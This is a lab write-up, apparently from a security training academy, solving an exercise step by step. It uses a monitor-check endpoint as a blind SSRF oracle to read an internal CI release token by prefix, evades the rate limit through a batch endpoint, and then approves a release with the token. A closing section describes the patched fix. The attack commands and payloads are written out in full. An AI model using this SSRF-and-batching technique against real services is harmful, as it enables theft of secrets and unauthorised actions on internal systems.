# REST-07 · Fifty checks per request

**Goal:** extract the CI release token and approve the pending release with
`POST /api/v2/integrations/ci/approvals`.

## 1. An API key and the oracle

Sign in at http://127.0.0.1:9080 as `maya.chen`, create a key on **Settings → API keys**, and read the endpoints on
**Developers** or `/api/v2/openapi.json`.

```
curl -s http://127.0.0.1:9080/api/v2/monitors/check -H "Authorization: Bearer $KEY" \
  -H 'Content-Type: application/json' \
  -d '{"url": "http://ci.nexalink.internal:8080/api/release-settings", "keyword": "\"release_token\":\""}'
{"status": "up", "response_ms": 3}
```

With a keyword, *up* means the answer contained it. The release token appears as `"release_token":"<token>"`
(8 characters, `a`–`z` and `2`–`7`), so a growing prefix reads it, but the endpoint allows 10 checks a minute: about
130 checks would take a quarter of an hour.

## 2. Fifty checks in one call

`POST /api/v2/batch` sends up to 50 API requests at once and counts as one request:

```json
{"requests": [
  {"method": "POST", "path": "/api/v2/monitors/check",
   "body": {"url": "http://ci.nexalink.internal:8080/api/release-settings", "keyword": "\"release_token\":\"a"}},
  {"method": "POST", "path": "/api/v2/monitors/check",
   "body": {"url": "http://ci.nexalink.internal:8080/api/release-settings", "keyword": "\"release_token\":\"b"}}
]}
```

Put all 32 candidates for the next character in one batch; exactly one answer is `up`. Eight batches give the token.

## 3. Approve

```
curl -s http://127.0.0.1:9080/api/v2/integrations/ci/approvals -H "Authorization: Bearer $KEY" \
  -H 'Content-Type: application/json' -d '{"key": "<token>"}'
{"approved": true, …}
```

The CI server approved the pending release with this reset's token after your checks had read its release settings,
and the academy marks the lab solved.

## In the patched build

The check goes through `safeFetch`: the CI server's corporate address is refused and the answer is the same `down` as
a missing keyword. The batch endpoint also counts every sub-request against the limit, so a batch of 33 checks runs
10 and answers 429 for the rest. The academy records *blocked*.
